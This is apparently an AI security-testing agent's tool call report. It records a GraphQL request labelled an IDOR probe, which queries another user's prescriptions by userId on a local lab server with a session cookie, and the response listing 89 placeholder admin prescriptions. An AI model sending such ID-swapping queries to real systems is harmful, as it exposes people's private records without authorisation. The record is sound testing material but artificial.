# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4
- **Identifier**: graphql_idor_userid1
- **Call ID**: 3Icg7DVFvRWMULKyz3KD0n3GjFg

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"query":"query { getPrescriptions(userId: 1) { id userId prescriptionDetails } }"}'
content-type: application/json
headers: 'Cookie: session=.eJwlzjkOwkAMAMC_bE2xh7325jORT0GbkArxdyLRTzGfsucR57Ns7-OKR9lfXraiabwYzT0kcQ1qYkxmLWYiEoEDTQ7rrtA75qhLuIUoQL1Ft-oBTXMimEqwV-BKgYgLMym8p3vmEB9MCKwC4nyjubCG1nJHrjOO_6aX7w87xzB9.apPD7g.U0sVLaVXsFhTS8XjKpvbX-O5q2k'
https: auto
method: POST
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:5003/graphql
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:5003/graphql)
[info] request packet (538 bytes):
POST /graphql HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Cookie: session=.eJwlzjkOwkAMAMC_bE2xh7325jORT0GbkArxdyLRTzGfsucR57Ns7-OKR9lfXraiabwYzT0kcQ1qYkxmLWYiEoEDTQ7rrtA75qhLuIUoQL1Ft-oBTXMimEqwV-BKgYgLMym8p3vmEB9MCKwC4nyjubCG1nJHrjOO_6aX7w87xzB9.apPD7g.U0sVLaVXsFhTS8XjKpvbX-O5q2k
Content-Length: 83

{"query":"query { getPrescriptions(userId: 1) { id userId prescriptionDetails } }"}
[info] remote 127.0.0.1:5003 is open
[info] dns: 479ns, connect: 372.452µs, server: 19.733485ms, total: 30.985913ms
[info] response: HTTP/1.1 200 OK (body size: 6332)
[info] request packet [size:538] saved to /home/djx/yakit-projects/temp/http-request-2379847870.txt
[info] response packet [size:6499] saved to /home/djx/yakit-projects/temp/http-response-3646783428.txt
[info] response packet (6499 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Thu, 03 Dec 2026 05:51:42 GMT
Content-Type: application/json
Connection: close
Content-Length: 6332

{"data":{"getPrescriptions":[{"id":1,"userId":1,"prescriptionDetails":"Prescription 1 for Admin"},{"id":2,"userId":1,"prescriptionDetails":"Prescription 2 for Admin"},{"id":3,"userId":1,"prescriptionDetails":"Prescription 3 for Admin"},{"id":4,"userId":1,"prescriptionDetails":"Prescription 4 for Admin"},{"id":5,"userId":1,"prescriptionDetails":"Prescription 5 for Admin"},{"id":6,"userId":1,"prescriptionDetails":"Prescription 6 for Admin"},{"id":7,"userId":1,"prescriptionDetails":"Prescription 7 for Admin"},{"id":8,"userId":1,"prescriptionDetails":"Prescription 8 for Admin"},{"id":9,"userId":1,"prescriptionDetails":"Prescription 9 for Admin"},{"id":10,"userId":1,"prescriptionDetails":"Prescription 10 for Admin"},{"id":11,"userId":1,"prescriptionDetails":"Prescription 11 for Admin"},{"id":12,"userId":1,"prescriptionDetails":"Prescription 12 for Admin"},{"id":13,"userId":1,"prescriptionDetails":"Prescription 13 for Admin"},{"id":14,"userId":1,"prescriptionDetails":"Prescription 14 for Admin"},{"id":15,"userId":1,"prescriptionDetails":"Prescription 15 for Admin"},{"id":16,"userId":1,"prescriptionDetails":"Prescription 16 for Admin"},{"id":17,"userId":1,"prescriptionDetails":"Prescription 17 for Admin"},{"id":18,"userId":1,"prescriptionDetails":"Prescription 18 for Admin"},{"id":19,"userId":1,"prescriptionDetails":"Prescription 19 for Admin"},{"id":20,"userId":1,"prescriptionDetails":"Prescription 20 for Admin"},{"id":21,"userId":1,"prescriptionDetails":"Prescription 21 for Admin"},{"id":22,"userId":1,"prescriptionDetails":"Prescription 22 for Admin"},{"id":23,"userId":1,"prescriptionDetails":"Prescription 23 for Admin"},{"id":24,"userId":1,"prescriptionDetails":"Prescription 24 for Admin"},{"id":25,"userId":1,"prescriptionDetails":"Prescription 25 for Admin"},{"id":26,"userId":1,"prescriptionDetails":"Prescription 26 for Admin"},{"id":27,"userId":1,"prescriptionDetails":"Prescription 27 for Admin"},{"id":28,"userId":1,"prescriptionDetails":"Prescription 28 for Admin"},{"id":29,"userId":1,"prescriptionDetails":"Prescription 29 for Admin"},{"id":30,"userId":1,"prescriptionDetails":"Prescription 30 for Admin"},{"id":31,"userId":1,"prescriptionDetails":"Prescription 31 for Admin"},{"id":32,"userId":1,"prescriptionDetails":"Prescription 32 for Admin"},{"id":33,"userId":1,"prescriptionDetails":"Prescription 33 for Admin"},{"id":34,"userId":1,"prescriptionDetails":"Prescription 34 for Admin"},{"id":35,"userId":1,"prescriptionDetails":"Prescription 35 for Admin"},{"id":36,"userId":1,"prescriptionDetails":"Prescription 36 for Admin"},{"id":37,"userId":1,"prescriptionDetails":"Prescription 37 for Admin"},{"id":38,"userId":1,"prescriptionDetails":"Prescription 38 for Admin"},{"id":39,"userId":1,"prescriptionDetails":"Prescription 39 for Admin"},{"id":40,"userId":1,"prescriptionDetails":"Prescription 40 for Admin"},{"id":41,"userId":1,"prescriptionDetails":"Prescription 41 for Admin"},{"id":42,"userId":1,"prescriptionDetails":"Prescription 42 for Admin"},{"id":43,"userId":1,"prescriptionDetails":"Prescription 43 for Admin"},{"id":44,"userId":1,"prescriptionDetails":"Prescription 44 for Admin"},{"id":45,"userId":1,"prescriptionDetails":"Prescription 45 for Admin"},{"id":46,"userId":1,"prescriptionDetails":"Prescription 46 for Admin"},{"id":47,"userId":1,"prescriptionDetails":"Prescription 47 for Admin"},{"id":48,"userId":1,"prescriptionDetails":"Prescription 48 for Admin"},{"id":49,"userId":1,"prescriptionDetails":"Prescription 49 for Admin"},{"id":50,"userId":1,"prescriptionDetails":"Prescription 50 for Admin"},{"id":51,"userId":1,"prescriptionDetails":"Prescription 51 for Admin"},{"id":52,"userId":1,"prescriptionDetails":"Prescription 52 for Admin"},{"id":53,"userId":1,"prescriptionDetails":"Prescription 53 for Admin"},{"id":54,"userId":1,"prescriptionDetails":"Prescription 54 for Admin"},{"id":55,"userId":1,"prescriptionDetails":"Prescription 55 for Admin"},{"id":56,"userId":1,"prescriptionDetails":"Prescription 56 for Admin"},{"id":57,"userId":1,"prescriptionDetails":"Prescription 57 for Admin"},{"id":58,"userId":1,"prescriptionDetails":"Prescription 58 for Admin"},{"id":59,"userId":1,"prescriptionDetails":"Prescription 59 for Admin"},{"id":60,"userId":1,"prescriptionDetails":"Prescription 60 for Admin"},{"id":61,"userId":1,"prescriptionDetails":"Prescription 61 for Admin"},{"id":62,"userId":1,"prescriptionDetails":"Prescription 62 for Admin"},{"id":63,"userId":1,"prescriptionDetails":"Prescription 63 for Admin"},{"id":64,"userId":1,"prescriptionDetails":"Prescription 64 for Admin"},{"id":65,"userId":1,"prescriptionDetails":"Prescription 65 for Admin"},{"id":66,"userId":1,"prescriptionDetails":"Prescription 66 for Admin"},{"id":67,"userId":1,"prescriptionDetails":"Prescription 67 for Admin"},{"id":68,"userId":1,"prescriptionDetails":"Prescription 68 for Admin"},{"id":69,"userId":1,"prescriptionDetails":"Prescription 69 for Admin"},{"id":70,"userId":1,"prescriptionDetails":"Prescription 70 for Admin"},{"id":71,"userId":1,"prescriptionDetails":"Prescription 71 for Admin"},{"id":72,"userId":1,"prescriptionDetails":"Prescription 72 for Admin"},{"id":73,"userId":1,"prescriptionDetails":"Prescription 73 for Admin"},{"id":74,"userId":1,"prescriptionDetails":"Prescription 74 for Admin"},{"id":75,"userId":1,"prescriptionDetails":"Prescription 75 for Admin"},{"id":76,"userId":1,"prescriptionDetails":"Prescription 76 for Admin"},{"id":77,"userId":1,"prescriptionDetails":"Prescription 77 for Admin"},{"id":78,"userId":1,"prescriptionDetails":"Prescription 78 for Admin"},{"id":79,"userId":1,"prescriptionDetails":"Prescription 79 for Admin"},{"id":80,"userId":1,"prescriptionDetails":"Prescription 80 for Admin"},{"id":81,"userId":1,"prescriptionDetails":"Prescription 81 for Admin"},{"id":82,"userId":1,"prescriptionDetails":"Prescription 82 for Admin"},{"id":83,"userId":1,"prescriptionDetails":"Prescription 83 for Admin"},{"id":84,"userId":1,"prescriptionDetails":"Prescription 84 for Admin"},{"id":85,"userId":1,"prescriptionDetails":"Prescription 85 for Admin"},{"id":86,"userId":1,"prescriptionDetails":"Prescription 86 for Admin"},{"id":87,"userId":1,"prescriptionDetails":"Prescription 87 for Admin"},{"id":88,"userId":1,"prescriptionDetails":"Prescription 88 for Admin"},{"id":89,"userId":1,"prescriptionDetails":"Prescription 89 for Admin"}]}}
``````````

## STDERR

(empty)
